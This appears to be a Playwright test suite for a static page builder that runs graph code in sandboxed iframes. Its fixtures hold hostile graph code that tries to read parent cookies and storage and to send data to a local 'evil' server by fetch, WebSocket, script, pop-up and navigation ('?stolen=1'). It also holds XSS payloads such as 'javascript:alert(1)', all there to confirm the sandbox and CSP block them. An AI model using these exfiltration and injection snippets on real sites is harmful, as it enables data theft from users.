// Builds pages with emitPageBundle and drives them in an installed Chrome. If no browser can be launched
// these tests fail: they never skip.
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { extname, join } from "node:path";
import { after, before, describe, test } from "node:test";
import { fileURLToPath } from "node:url";
import { type Browser, type BrowserContextOptions, chromium, type FrameLocator, type Page } from "playwright";
import { emitPageBundle } from "../../page/src/compile.js";
import { imageSize } from "../../page/src/image-size.js";
import { follow, landed, outline, sidebar } from "./nav.js";

const SANDBOX = "allow-scripts";
const CSP = "default-src 'none'; script-src 'unsafe-inline' blob:; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'";

const viewer = fileURLToPath(new URL("../../dist/page/", import.meta.url));
const example = fileURLToPath(new URL("../../examples/culex-pipiens-pangenome/", import.meta.url));
const temp = mkdtempSync(join(tmpdir(), "quod-page-"));
const culexOut = join(temp, "site", "culex-repo"); // served at /culex-repo/, as GitHub Pages does
const probeOut = join(temp, "site", "probe");
const readJson = (path: string) => JSON.parse(readFileSync(path, "utf8"));

// ---------- A small crate whose graphs exercise the runtime ----------

const NEWICK = { tree_a: "((A:1,B:2):3,C:4);\n", tree_b: "(Ünï:1,'x y':2);\n" };

/** Shows what render() was given, and uses every kit control. */
const PROBE = `
export const meta = {};
let renders = 0;
export default async function render(ctx) {
  const { root, data, theme, width, height, compact, embed, pixelRatio, kit, onExportReady } = ctx;
  renders += 1;
  const log = [];
  const svg = kit.svg('svg', { width, height: height - 60, viewBox: [0, 0, width, height - 60].join(' '), id: 'chart' });
  const out = kit.svg('text', { id: 'log', x: 10, y: 200, fill: theme.tokens.ink, 'font-family': theme.tokens.font });
  const note = (entry) => { log.push(entry); out.textContent = JSON.stringify(log); };
  root.append(kit.svg('desc', { id: 'ctx' }, JSON.stringify({
    renders, rows: data.tables.points, tables: Object.keys(data.tables), files: data.files, mode: theme.mode, bg: theme.tokens.bg,
    categorical: theme.categorical, width, height, compact, embed, pixelRatio,
    libs: [typeof ctx.Plot.plot, typeof ctx.d3.scaleLinear, ctx.THREE.REVISION, typeof ctx.OrbitControls],
  })));
  data.tables.points.length = 0; // must not leak into the next pass
  let select;
  if (!embed) {
    const bar = kit.ui.controlBar(root, { hint: 'One hint', compact });
    const options = Array.from({ length: 30 }, (_, i) => ({ value: i, label: 'Option ' + i, marker: i ? undefined : theme.tokens.accent }));
    select = kit.ui.select(bar.controlsEl, { label: 'Pick', options, value: 2, onChange: (v) => note(['select', v]) });
    kit.ui.segmented(bar.controlsEl, { label: 'Mode', options: [{ value: 'a', label: 'Aa' }, { value: 'b', label: 'Bb' }], value: 'a', onChange: (v) => note(['segmented', v]) });
    kit.ui.toggle(bar.controlsEl, { label: 'Marks', checked: true, onChange: (v) => note(['toggle', v]) });
    kit.ui.search(bar.controlsEl, { placeholder: 'Find a gene', options: ['alpha1', 'alpha2', 'beta'].map((g) => ({ value: g, label: g })), onSelect: (v) => note(['search', v]) });
    select.setValue(3);
  }
  const lay = kit.layout({ width, height: height - 60, compact });
  svg.append(kit.svg('rect', { id: 'mark', x: width / 2 - 50, y: 60, width: 100, height: 100, fill: '#ff0000' }));
  svg.append(kit.svg('rect', { x: 0, y: 220, width, height: 60, fill: '#00ff00', 'data-export-ignore': '' }));
  svg.append(kit.ndMarker(20, 20, 5, theme), out);
  kit.axisTitles(svg, { x: 'X title', y: 'Y title', width, height: height - 60, lay, theme });
  root.append(svg);
  const tip = kit.tooltip(root, theme);
  const mark = svg.querySelector('#mark');
  mark.addEventListener('pointermove', (event) => tip.show(event, ['Readout', '<b>text only</b>']));
  mark.addEventListener('pointerleave', () => tip.hide());
  onExportReady({ kind: 'svg', element: root });
  return { reset() { note(['reset']); }, destroy() { select?.destroy(); tip.destroy(); } };
}`;

const WEBGL = `
export const meta = {};
export default async function render({ root, theme, width, height, pixelRatio, THREE, OrbitControls, kit, onExportReady }) {
  const renderer = new THREE.WebGLRenderer({ antialias: true, preserveDrawingBuffer: true });
  renderer.setPixelRatio(pixelRatio);
  renderer.setSize(width, height);
  renderer.setClearColor(theme.tokens.bg);
  root.append(renderer.domElement);
  const scene = new THREE.Scene();
  const camera = new THREE.PerspectiveCamera(45, width / height, 0.1, 100);
  camera.position.z = 5;
  scene.add(new THREE.Mesh(new THREE.BoxGeometry(2, 2, 2), new THREE.MeshBasicMaterial({ color: '#ff0000' })));
  const label = kit.labelCanvas(['A label'], { theme, size: 16, pixelRatio });
  const sprite = new THREE.Sprite(new THREE.SpriteMaterial({ map: new THREE.CanvasTexture(label) }));
  sprite.position.y = 1.6;
  scene.add(sprite);
  const controls = new OrbitControls(camera, renderer.domElement);
  renderer.render(scene, camera);
  onExportReady({ kind: 'webgl', canvas: renderer.domElement });
  return { reset() { controls.reset(); }, destroy() { controls.dispose(); renderer.dispose(); renderer.forceContextLoss?.(); } };
}`;

/** On a real click, so pop-ups and top navigation are not merely stopped for want of a user gesture. */
const HOSTILE = `
export const meta = {};
export default async function render({ root, data, kit, onExportReady }) {
  const evil = data.files.evil.trim();
  const attempts = {
    parentDom: () => parent.document.title,
    parentCookie: () => parent.document.cookie,
    parentStorage: () => parent.localStorage.getItem('secret'),
    ownCookie: () => document.cookie,
    ownStorage: () => localStorage.getItem('secret'),
    fetchExternal: async () => (await fetch(evil + '/fetch')).status,
    fetchHost: async () => (await fetch(document.baseURI)).status,
    xhr: () => new Promise((resolve, reject) => { const x = new XMLHttpRequest(); x.onload = () => resolve('loaded'); x.onerror = () => reject(new Error('blocked')); x.open('GET', evil + '/xhr'); x.send(); }),
    socket: () => new Promise((resolve, reject) => { const s = new WebSocket(evil.replace('http', 'ws') + '/ws'); s.onopen = () => resolve('open'); s.onerror = () => reject(new Error('blocked')); }),
    image: () => new Promise((resolve, reject) => { const i = new Image(); i.onload = () => resolve('loaded'); i.onerror = () => reject(new Error('blocked')); i.src = evil + '/image.svg'; }),
    script: () => new Promise((resolve, reject) => { const s = document.createElement('script'); s.onload = () => resolve('loaded'); s.onerror = () => reject(new Error('blocked')); s.src = evil + '/script.js'; document.head.append(s); }),
    remoteImport: () => import(evil + '/module.js').then(() => 'imported'),
    popup: () => { if (window.open(evil + '/popup')) return 'opened'; throw new Error('no window'); },
    webrtc: () => new RTCPeerConnection() && 'connected',
    topLocation: () => { window.top.location = evil + '/top'; return 'navigated'; },
    topHref: () => { window.top.location.href = evil + '/top'; return 'navigated'; },
  };
  const go = kit.svg('svg', { id: 'go', width: 200, height: 100 });
  go.append(kit.svg('rect', { width: 200, height: 100, fill: 'red' }));
  const out = kit.svg('desc', { id: 'results' });
  root.append(go, out);
  go.addEventListener('click', async () => {
    const results = {};
    for (const [name, attempt] of Object.entries(attempts)) {
      try { results[name] = 'ALLOWED: ' + await attempt(); } catch (error) { results[name] = 'blocked: ' + error.name; }
    }
    results.control = 'ran';
    out.textContent = JSON.stringify(results);
  });
  onExportReady({ kind: 'svg', element: root });
}`;

/** Tries to carry data out by navigating its own iframe, which neither the sandbox nor connect-src stops. */
const RUNAWAY = `
export const meta = {};
export default async function render({ root, data, kit }) {
  const go = kit.svg('svg', { id: 'go', width: 200, height: 100 });
  go.append(kit.svg('rect', { width: 200, height: 100, fill: 'red' }));
  go.addEventListener('click', () => { location.href = data.files.evil.trim() + '/self?stolen=1'; });
  root.append(go);
}`;

const BROKEN = "export const meta = {};\nexport default async function render() { throw new Error('<b>bad</b> data'); }";

const SYNTAX = "export const meta = {};\nexport default function render( {";
const NO_DEFAULT = "export const meta = {};\nexport function render() {}";

function writeProbeCrate(dir: string, evil: string) {
  const { crate, preprint } = { crate: readJson(join(example, "ro-crate-metadata.json")), preprint: readJson(join(example, "preprint.json")) };
  const root = structuredClone(crate["@graph"].find((entity: any) => entity["@id"] === "./"));
  const write = (path: string, text: string) => {
    mkdirSync(join(dir, path, ".."), { recursive: true });
    writeFileSync(join(dir, path), text);
  };
  const entities: any[] = [];
  write("data/points.csv", 'name,x,n,ok\n"a, ""b""",1.50,3,TRUE\nNA,,-2,false\n');
  write("data/points.schema.json", JSON.stringify({
    missingValues: ["", "NA"],
    primaryKey: ["n"],
    fields: [
      { name: "name", type: "string", description: "A name." },
      { name: "x", type: "number", description: "A value.", unit: "µmol/g Hb" },
      { name: "n", type: "integer", description: "A count." },
      { name: "ok", type: "boolean", description: "A flag." },
    ],
  }));
  entities.push(
    { "@id": "data/points.csv", "@type": "File", "conformsTo": { "@id": "data/points.schema.json" }, "quod:tableName": "points" },
    { "@id": "data/points.schema.json", "@type": "File" },
  );
  for (const [key, text] of Object.entries({ ...NEWICK, evil })) {
    write(`data/${key}.nwk`, text);
    entities.push({ "@id": `data/${key}.nwk`, "@type": "File", name: key, "quod:fileKey": key });
  }
  const graphs: [string, string, string, string[], string[]][] = [
    ["probe", "svg", PROBE, ["points"], ["tree_a", "tree_b"]],
    ["webgl", "webgl", WEBGL, [], []],
    ["hostile", "svg", HOSTILE, [], ["evil"]],
    ["runaway", "svg", RUNAWAY, [], ["evil"]],
    ["broken", "svg", BROKEN, [], []],
    ["syntax", "svg", SYNTAX, [], []],
    ["nodefault", "svg", NO_DEFAULT, [], []],
  ];
  for (const [id, kind, source, tables, files] of graphs) {
    write(`graphs/${id}.js`, source);
    entities.push({
      "@id": `graphs/${id}.js`, name: `Graph ${id} <script>alert(1)</script>`, "quod:subtitle": "Sub", "quod:caption": "Cap",
      "quod:sourceFigure": "Fig. 1", "quod:kind": kind, "quod:inputs": { tables, files },
    });
  }
  write("figures/fig 1.svg", '<svg xmlns="http://www.w3.org/2000/svg" width="40" height="20"><rect width="40" height="20" fill="teal"/></svg>');
  root.hasPart = entities.map((entity) => ({ "@id": entity["@id"] }));
  delete root["quod:fullData"];
  return {
    crate: { "@context": crate["@context"], "@graph": [root, ...entities] },
    preprint: {
      ...preprint,
      title: 'A <i>title</i> & "quotes"',
      sections: [
        { id: "intro", heading: "Introduction", paragraphs: ["See https://example.org/a_(b). <img src=x onerror=alert(1)>"], subsections: [{ id: "aim", heading: "Aim", paragraphs: ["Text."] }] },
        { id: "synteny", heading: "Synteny", paragraphs: ["One."] },
        { id: "synteny", heading: "Synteny", paragraphs: ["Two."] },
        { id: "funding", heading: "Funding", paragraphs: ["None."] },
      ],
      figures: [{ id: "fig1", label: "Fig. 1", caption: "A caption.", path: "figures/fig 1.svg" }],
      references: [{ id: "r1", text: "A reference.", doi: "10.1000/xyz" }],
    },
  };
}

// ---------- Servers and browser ----------

const MIME: Record<string, string> = {
  ".html": "text/html; charset=utf-8", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".svg": "image/svg+xml", ".woff2": "font/woff2",
};
const listen = (server: Server) => new Promise<string>((resolve) => {
  server.listen(0, "127.0.0.1", () => resolve(`http://127.0.0.1:${(server.address() as AddressInfo).port}`));
});

let browser: Browser;
let site: string;
let evil: string;
const evilHits: string[] = [];

const siteServer = createServer((request, response) => {
  const path = decodeURIComponent(new URL(request.url!, "http://site").pathname);
  const file = join(temp, "site", path.endsWith("/") ? `${path}index.html` : path);
  if (!existsSync(file)) { response.writeHead(404).end(); return; }
  response.writeHead(200, { "content-type": MIME[extname(file)] ?? "text/plain; charset=utf-8" }).end(readFileSync(file));
});
// Answers anyone, so only the sandbox and the CSP stand between a graph and it.
const evilServer = createServer((request, response) => {
  evilHits.push(request.url!);
  response.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/plain" }).end("ok");
});

/** GitHub's runners ship Chrome and Windows ships Edge, so nothing has to be downloaded. */
async function launch(): Promise<Browser> {
  const args = ["--use-angle=swiftshader", "--enable-unsafe-swiftshader"]; // WebGL without a GPU
  const failures: string[] = [];
  for (const channel of ["chrome", "msedge", undefined]) {
    try {
      return await chromium.launch({ channel, args });
    } catch (error) {
      failures.push(`${channel ?? "bundled chromium"}: ${String(error).split("\n")[0]}`);
    }
  }
  throw new Error(`No browser could be launched.\n${failures.join("\n")}`);
}

before(async () => {
  [site, evil] = await Promise.all([listen(siteServer), listen(evilServer)]);
  const crateDir = join(temp, "probe-crate");
  const probe = writeProbeCrate(crateDir, evil);
  browser = await launch();
  console.log(`Browser: Chromium ${browser.version()}`);
  emitPageBundle({
    crateDir: example,
    crate: readJson(join(example, "ro-crate-metadata.json")),
    preprint: readJson(join(example, "preprint.json")),
    promptMd: readFileSync(join(example, "PROMPT.md"), "utf8"),
    headJsonLd: [{ "@type": "Dataset", name: "</script><script>alert(1)</script>" }],
    basePath: "/culex-repo/",
    makeOneUrl: "https://example.org/make",
  }, culexOut);
  emitPageBundle({ crateDir, ...probe, promptMd: "About {{title}} {{unknown}}", basePath: "https://example.org/probe" }, probeOut);
});

after(async () => {
  await browser?.close();
  siteServer.close();
  evilServer.close();
  rmSync(temp, { recursive: true, force: true });
});

/** A page that records anything it asks of another origin, and every error it logs. */
async function open(path: string, { still = false, ...options }: BrowserContextOptions & { still?: boolean } = {}) {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, colorScheme: "dark", reducedMotion: "reduce", ...options });
  context.setDefaultTimeout(15000);
  // `still`: graphs do not start as they come near, only where a link leads. They keep their place, and a small CI
  // runner its time: each one is a frame of its own with a copy of the libraries.
  if (still) await context.addInitScript(() => { IntersectionObserver.prototype.observe = () => {}; });
  const page = await context.newPage();
  const outside: string[] = [];
  const errors: string[] = [];
  page.on("request", (request) => { if (/^(https?|wss?):/.test(request.url()) && !request.url().startsWith(site)) outside.push(request.url()); });
  page.on("console", (message) => { if (message.type() === "error") errors.push(message.text()); });
  page.on("pageerror", (error) => errors.push(error.message));
  await page.goto(`${site}${path}`);
  return { context, page, outside, errors };
}

async function graph(page: Page, id: string, state = "ready"): Promise<FrameLocator> {
  await page.locator(`#g-${id}`).scrollIntoViewIfNeeded();
  await page.locator(`#g-${id} [data-state="${state}"]`).waitFor();
  return page.frameLocator(`#g-${id} iframe`);
}
const context = async (frame: FrameLocator) => JSON.parse((await frame.locator("#ctx").textContent())!);
async function until<T>(read: () => Promise<T>, ok: (value: T) => boolean, what: string): Promise<T> {
  const end = Date.now() + 10000;
  for (;;) {
    const value = await read();
    if (ok(value)) return value;
    if (Date.now() > end) assert.fail(`timed out waiting for ${what}; last: ${JSON.stringify(value)}`);
    await new Promise((resolve) => setTimeout(resolve, 50));
  }
}

/** Click Download PNG and measure the file in the page. Points are fractions of the 864x500 graph area. */
async function exportPng(page: Page, id: string, points: [number, number][]) {
  const [file] = await Promise.all([page.waitForEvent("download"), page.locator(`#g-${id} [data-action="export"]`).click()]);
  const bytes = readFileSync(await file.path());
  assert.equal(bytes.subarray(1, 4).toString(), "PNG");
  await page.evaluate("globalThis.__name = (value) => value"); // esbuild wraps the named functions below in it
  const measured = await page.evaluate(async ({ base64, points }) => {
    const image = await createImageBitmap(await (await fetch(`data:image/png;base64,${base64}`)).blob());
    const canvas = new OffscreenCanvas(image.width, image.height);
    const context = canvas.getContext("2d")!;
    context.drawImage(image, 0, 0);
    const { data } = context.getImageData(0, 0, image.width, image.height);
    const at = (x: number, y: number) => [...data.slice((y * image.width + x) * 4, (y * image.width + x) * 4 + 3)].join();
    const background = at(2, 2);
    const count = (from: number, to: number, test: (colour: string) => boolean) => {
      let n = 0;
      for (let y = Math.round(from); y < to; y += 2) for (let x = 0; x < image.width; x += 2) if (test(at(x, y))) n += 1;
      return n;
    };
    const s = 2.4;
    // Up from the bottom: 48px of padding and the 69px footer strip.
    const footer = image.height - 69 * s;
    const top = footer - 548 * s;
    return {
      width: image.width,
      background,
      title: count(0, top, (c) => c !== background),
      body: count(top, footer - 48 * s, (c) => c !== background),
      footer: count(footer + 10, image.height, (c) => c !== background),
      green: count(0, image.height, (c) => c === "0,255,0"),
      points: points.map(([x, y]) => at(Math.round((48 + 864 * x) * s), Math.round(top + 500 * y * s))),
    };
  }, { base64: bytes.toString("base64"), points });
  return { name: file.suggestedFilename(), ...measured };
}

// ---------- Tests ----------

test("the built Culex page is self-contained, relative and verbatim", () => {
  const html = readFileSync(join(culexOut, "index.html"), "utf8");
  const preprint = readJson(join(example, "preprint.json"));
  assert.ok(html.includes(`tabindex="-1">${preprint.title}</h1>`));
  for (const author of preprint.authors) assert.ok(html.includes(author));
  for (const [, , url] of html.matchAll(/<(script|link|img|iframe)\b[^>]*?\s(?:src|href)="([^"]+)"/g)) {
    assert.ok(!/^(https?:)?\/\//.test(url) && !url.startsWith("/"), `not relative: ${url.slice(0, 80)}`);
  }
  for (const [, url] of html.matchAll(/href="((?:data|assets|figures)\/[^"]+|[\w-]+\.json)"/g)) {
    if (url === "croissant.json") continue; // written by `quod-bio build`, covered in build.test.ts
    assert.ok(existsSync(join(culexOut, decodeURIComponent(url))), `missing ${url}`);
  }
  assert.doesNotMatch(html, /<\/script><script>alert/);
  assert.doesNotMatch(/id="citation">([^<]*)</.exec(html)![1], /quod/i);
  // Curation notes are Quod's own words, so they stay out of the page.
  assert.ok(!html.includes("Preprint licence cc_by: bioRxiv API"));
  assert.ok(existsSync(join(culexOut, "assets/THIRD-PARTY-LICENSES.txt")));
});

test("the top bar's button leads to the Quod homepage, unless a host gives another web address", () => {
  const target = (html: string) => /<a class="[^"]*q-nav__cta" href="([^"]*)"/.exec(html)![1];
  assert.equal(target(readFileSync(join(probeOut, "index.html"), "utf8")), "https://quod.bio");
  assert.equal(target(readFileSync(join(culexOut, "index.html"), "utf8")), "https://example.org/make");
  const crateDir = join(temp, "probe-crate-button");
  const outDir = join(temp, "button");
  emitPageBundle({ crateDir, ...writeProbeCrate(crateDir, evil), makeOneUrl: "javascript:alert(1)" }, outDir);
  assert.equal(target(readFileSync(join(outDir, "index.html"), "utf8")), "https://quod.bio");
});

test("a Quod has a Download Quod button only where the host gives a safe .zip address", () => {
  const crateDir = join(temp, "probe-crate-zip");
  const probe = writeProbeCrate(crateDir, evil);
  const build = (downloadQuod?: Parameters<typeof emitPageBundle>[0]["downloadQuod"]) => {
    const outDir = join(temp, "zip");
    emitPageBundle({ crateDir, ...probe, downloadQuod }, outDir);
    return readFileSync(join(outDir, "index.html"), "utf8");
  };
  const buttons = (html: string) => [...html.matchAll(/<a class="q-btn q-btn--ghost q-zip" href="([^"]*)" download="([^"]*)">/g)].map(([, href, name]) => [href, name]);
  assert.doesNotMatch(build(), /Download Quod|q-data__zip/);
  for (const url of ["javascript:alert(1)", "JavaScript:alert(1)", " javascript:alert(1)", "java\tscript:alert(1)", "data:application/zip,x", "//other.example/a.zip", "/\\other.example/a.zip", ""]) {
    assert.doesNotMatch(build({ url }), /Download Quod|q-data__zip/, JSON.stringify(url));
  }
  for (const url of ["quod.zip", "/api/quods/probe.zip?v=2", "https://example.org/probe.zip"]) {
    assert.deepEqual(buttons(build({ url })).map(([href]) => href), [url, url]);
  }
  const html = build({ url: "probe.zip", size: 4_200_000, filename: 'a"b.zip' });
  assert.deepEqual(buttons(html), [["probe.zip", "a&quot;b.zip"], ["probe.zip", "a&quot;b.zip"]]);
  assert.match(html, /Download Quod <span class="q-mono q-muted">\.zip · 4\.2 MB<\/span>/);
  const large = build({ tooLarge: true, size: 250_000_000, limit: 100_000_000 });
  assert.match(large, /This Quod is 250 MB \(over the 100 MB zip limit\) — download individual tables below or open it with quod-bio\./);
  assert.doesNotMatch(large, /Download Quod|q-zip/);
  assert.match(build({ tooLarge: true }), /This Quod is too large to download as one zip — download/);
  assert.doesNotMatch(html, /hosted elsewhere and linked individually/);
  // Without a paper the overview has the button; an external table is not in the .zip, and the Data view says so.
  const root = probe.crate["@graph"].find((entity: any) => entity["@id"] === "./");
  root["quod:fullData"] = [{ name: "big.csv", contentSize: 1, sha256: "0".repeat(64), url: "https://example.org/big.csv", license: "x", encodingFormat: "text/csv", tableName: "big", schema: "data/points.schema.json" }];
  const outDir = join(temp, "zip-dataset");
  emitPageBundle({ crateDir, crate: probe.crate, downloadQuod: { url: "probe.zip" } }, outDir);
  const dataset = readFileSync(join(outDir, "index.html"), "utf8");
  assert.match(dataset, /id="overview"[\s\S]*q-zip[\s\S]*id="data"/);
  assert.equal(buttons(dataset).length, 2);
  assert.match(dataset, /External tables are hosted elsewhere and linked individually below\./);
});

// A host's editor reads these from the stylesheet as text, without resolving var().
test("the stylesheet keeps the names and literal values that hosts read", () => {
  const css = readFileSync(join(viewer, "quod-page.css"), "utf8");
  const names = ["bg", "surface", "subtle", "ink", "muted", "rule", "rule-strong", "accent", "accent-2", "accent-3", "cobalt", "warm"];
  for (const selector of [":root", ":root[data-theme=light]"]) {
    const rule = css.slice(css.indexOf(`${selector}{`)).split("}")[0]!;
    for (const name of names) assert.match(rule, new RegExp(`--q-${name}: ?#[0-9a-f]{6}(;|$)`), `${selector} --q-${name}`);
  }
  assert.doesNotMatch(css, /Schibsted/);
});

test("a missing JSON twin is generated, and files outside the crate are refused", () => {
  assert.deepEqual(readJson(join(probeOut, "data/points.json")), [
    { name: 'a, "b"', x: 1.5, n: 3, ok: true },
    { name: null, x: null, n: -2, ok: false },
  ]);
  const crateDir = join(temp, "probe-crate");
  const { crate, preprint } = writeProbeCrate(crateDir, evil);
  writeFileSync(join(temp, "outside.png"), "x");
  assert.throws(() => emitPageBundle({
    crateDir, crate, promptMd: "", preprint: { ...preprint, figures: [{ id: "f", label: "F", caption: "c", path: "../outside.png" }] },
  }, join(temp, "refused")), /outside the crate/);
  // Inside the crate, but by a route that would land beside the output folder.
  assert.throws(() => emitPageBundle({
    crateDir, crate, preprint: { ...preprint, figures: [{ id: "f", label: "F", caption: "c", path: "../probe-crate/figures/fig 1.svg" }] },
  }, join(temp, "refused")), /outside the output folder/);
});

test("an image has its size in the HTML, so that one that loads late moves nothing", () => {
  assert.deepEqual(imageSize(readFileSync(fileURLToPath(new URL("fixtures/markdown-paper/assets/pipeline.png", import.meta.url)))), { width: 1280, height: 240 });
  assert.deepEqual(imageSize(Buffer.from("47494638396128001400", "hex")), { width: 40, height: 20 });
  // A JPEG with an APP0 and a Huffman table before its progressive frame of 300 by 200.
  assert.deepEqual(imageSize(Buffer.from("ffd8ffe000040000ffc400040000ffc2000b0800c8012c01011100", "hex")), { width: 300, height: 200 });
  for (const other of ["", "ffd8", "ffd8ffe0ffff", "52494646000000005745425056503820"]) assert.equal(imageSize(Buffer.from(other, "hex")), undefined, other);
});

test("files the build has hashed keep their bytes, and stale ones are replaced", () => {
  const crateDir = join(temp, "probe-crate-built");
  const { crate, preprint } = writeProbeCrate(crateDir, evil);
  const outDir = join(temp, "built");
  mkdirSync(join(outDir, "data"), { recursive: true });
  const twin = '[\n{"name":"built","x":1,"n":1,"ok":true}\n]\n';
  writeFileSync(join(outDir, "data/points.json"), twin);
  writeFileSync(join(outDir, "data/points.csv"), "stale");
  crate["@graph"].push({ "@id": "data/points.json", "@type": "File", sha256: createHash("sha256").update(twin).digest("hex") });
  emitPageBundle({ crateDir, crate, preprint, basePath: "/quods/probe/" }, outDir);
  assert.equal(readFileSync(join(outDir, "data/points.json"), "utf8"), twin);
  assert.equal(readFileSync(join(outDir, "data/points.csv"), "utf8"), readFileSync(join(crateDir, "data/points.csv"), "utf8"));
  assert.ok(!existsSync(join(outDir, "PROMPT.md")), "no PROMPT.md is made up");
});

describe("in the browser", { concurrency: 4, timeout: 180000 }, () => {
  test("Culex under a /<repo>/ path: one page, three graphs, nothing from outside", async () => {
    const { page, outside, errors, context: tab } = await open("/culex-repo/");
    const title = readJson(join(example, "preprint.json")).title;
    assert.equal(await page.locator("#paper-title").innerText(), title);
    assert.equal(await page.locator("#quod-static").count(), 0, "the static summary is gone once the page starts");
    assert.equal(await page.locator("h1").count(), 1);
    assert.equal(await page.locator("#paper-title").evaluate((node) => getComputedStyle(node).textAlign), "left");
    assert.deepEqual(await outline(page), { parts: ["preprint", "data"], graphs: ["g-shared-alleles", "g-absence-tests", "g-synteny-dotplots"] });

    const more = page.locator(".q-toc__more");
    assert.equal(await more.getAttribute("open"), null);
    await more.locator("summary").click();
    await more.getByText("Data Availability").click();
    assert.match(page.url(), /#s-data-availability$/);
    await until(() => page.locator("#s-data-availability").evaluate((node) => node.getBoundingClientRect().top), (top) => top > 40 && top < 200, "the section to scroll into view");

    await follow(page, "#visualise");
    for (const id of ["shared-alleles", "absence-tests", "synteny-dotplots"]) {
      const frame = await graph(page, id);
      const iframe = page.locator(`#g-${id} iframe`);
      assert.equal(await iframe.getAttribute("sandbox"), SANDBOX);
      assert.equal(await frame.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute("content"), CSP);
      assert.ok(await frame.locator("svg[role=img] *").count() > 20, `${id} drew something`);
    }

    await follow(page, "#data");
    await follow(page, "#data-tables");
    await landed(page, "#data-tables");
    // Until the next frame is painted, Chromium still sends clicks to the graph iframes that were just here.
    await page.evaluate(async () => { for (let i = 0; i < 2; i += 1) await new Promise(requestAnimationFrame); });
    assert.equal(await page.locator(".q-row__main[open]").count(), 0);
    const row = page.locator(".q-row", { hasText: "d_statistics" });
    // Under load two frames are not always enough, so click again only while the row is still closed.
    await until(async () => {
      if (!(await row.locator(".q-row__main[open]").count())) await row.locator(".q-row__main > summary").click();
      return row.locator(".q-row__main[open]").count();
    }, (open) => open === 1, "the table row to open");
    await row.getByText("16 rows · 16 columns").waitFor();
    await row.locator(".q-menu > summary").click();
    assert.deepEqual(await row.locator(".q-menu__list a").evaluateAll((links) => links.map((link) => link.getAttribute("href"))), ["data/d_statistics.csv", "data/d_statistics.json"]);
    await page.keyboard.press("Escape");
    assert.equal(await row.locator(".q-menu[open]").count(), 0);
    const prompt = (await page.locator("#prompt").textContent())!;
    for (const part of [title, "https://doi.org/10.64898/2026.07.25.740720", "Only 59% of the four taxon gene trees agreed", `${site}/culex-repo/data/d_statistics.csv`, "# Starter prompt"]) {
      assert.ok(prompt.includes(part), `prompt: ${part}`);
    }
    const claude = (await page.locator('[data-chat="Claude"]').getAttribute("href"))!;
    assert.ok(claude.startsWith("https://claude.ai/new?q=") && claude.length < 6100, `${claude.length}`);

    const left = await page.evaluate(() => scrollY);
    await page.goBack();
    await landed(page, "#data");
    await page.goBack();
    await until(() => page.evaluate(() => [location.hash, scrollY] as const), ([hash, y]) => hash === "#visualise" && y < left, "the figures, where they were left");
    assert.deepEqual(outside, []);
    assert.deepEqual(errors, []);
    await tab.close();
  });

  test("a phone gets compact graphs, a contents bar and no sideways scroll", async () => {
    const { page, errors, context: tab } = await open("/culex-repo/", { viewport: { width: 375, height: 812 }, isMobile: true, hasTouch: true, still: true });
    assert.equal(await page.locator(".q-toc__body").isVisible(), false);
    await page.locator(".q-toc__toggle").tap();
    await page.locator(".q-toc__body").getByText("Introduction").tap();
    assert.equal(await page.locator(".q-toc__body").isVisible(), false);
    for (const view of ["preprint", "visualise", "data"]) {
      await follow(page, `#${view}`);
      await landed(page, `#${view}`);
      assert.equal(await page.locator(".q-toc__body").isVisible(), false, "the drawer closes");
      assert.equal(await page.evaluate(() => document.documentElement.scrollWidth), 375, view);
    }
    await page.goto(`${site}/probe/#g-probe`);
    const given = await context(await graph(page, "probe"));
    assert.deepEqual([given.width, given.height, given.compact], [351, 640, true]);
    assert.deepEqual(errors, []);
    await tab.close();
  });

  for (const [device, viewport] of [["desktop", { width: 1280, height: 800 }], ["phone", { width: 390, height: 844 }]] as const) {
    for (const colorScheme of ["dark", "light"] as const) {
      test(`one sidebar leads everywhere: ${device}, ${colorScheme}`, async () => {
        const { page, outside, errors, context: tab } = await open("/culex-repo/", { viewport, colorScheme, still: true, ...(device === "phone" ? { isMobile: true, hasTouch: true } : {}) });
        const sideways = () => page.evaluate(() => document.documentElement.scrollWidth - innerWidth);
        const view = () => page.locator("html").getAttribute("data-view");
        assert.equal(await page.locator(".q-pager").count(), 0);

        const brand = page.locator("a.q-nav__brand");
        assert.equal(await brand.innerText(), "Quod");
        assert.deepEqual(await brand.locator("span").evaluate((node) => { const css = getComputedStyle(node); return [css.fontFamily.split(",")[0], css.fontSize, css.top]; }), ["Newsreader", "24px", "2px"]);
        const [mark, word] = await brand.evaluate((node) => [...node.children].map((child) => child.getBoundingClientRect().toJSON()));
        assert.equal(Math.round(word.left - mark.right), 8);
        assert.equal(await page.locator(".q-nav__cta").innerText(), "Make your own");
        const bar = await page.locator(".q-nav").evaluate((node) => [...node.children].filter((child) => getComputedStyle(child).visibility === "visible").map((child) => child.getBoundingClientRect()).map(({ left, right }) => [left, right]));
        for (const [i, [left, right]] of bar.entries()) assert.ok(left! >= (bar[i - 1]?.[1] ?? 0) && right! <= viewport.width, "nothing in the top bar overlaps");

        const groups = await sidebar(page);
        assert.deepEqual(Object.keys(groups), ["Publication", "Data"]);
        assert.deepEqual(groups.Publication!.slice(0, 2), ["Abstract", "Introduction"]);
        assert.deepEqual(groups.Data, ["Figures", "Data tables", "Machine-readable files", "Citation", "Discuss with AI"]);
        for (const file of ["ro-crate-metadata.json", "croissant.json", "llms.txt"]) assert.equal(await page.locator(`.q-toc__item[href="${file}"]`).count(), 1);

        for (const [href, expected, current] of [
          ["#visualise", "data", "#visualise"], ["#g-absence-tests", "data", "#g-absence-tests"], ["#data-tables", "data", "#data-tables"],
          ["#t-inversions", "data", "#t-inversions"], ["#data-citation", "data", "#data-citation"], ["#data-ai", "data", "#data-ai"],
          ["#s-introduction", "preprint", "#s-introduction"], ["#data", "data", "#visualise"], ["#preprint", "preprint", "#s-abstract"],
        ] as const) {
          await follow(page, href);
          await landed(page, href);
          await until(view, (value) => value === expected, `${href} to be in its group`);
          await until(() => page.evaluate(() => location.hash), (value) => value === href, `${href} in the address`);
          assert.equal(await sideways(), 0, href);
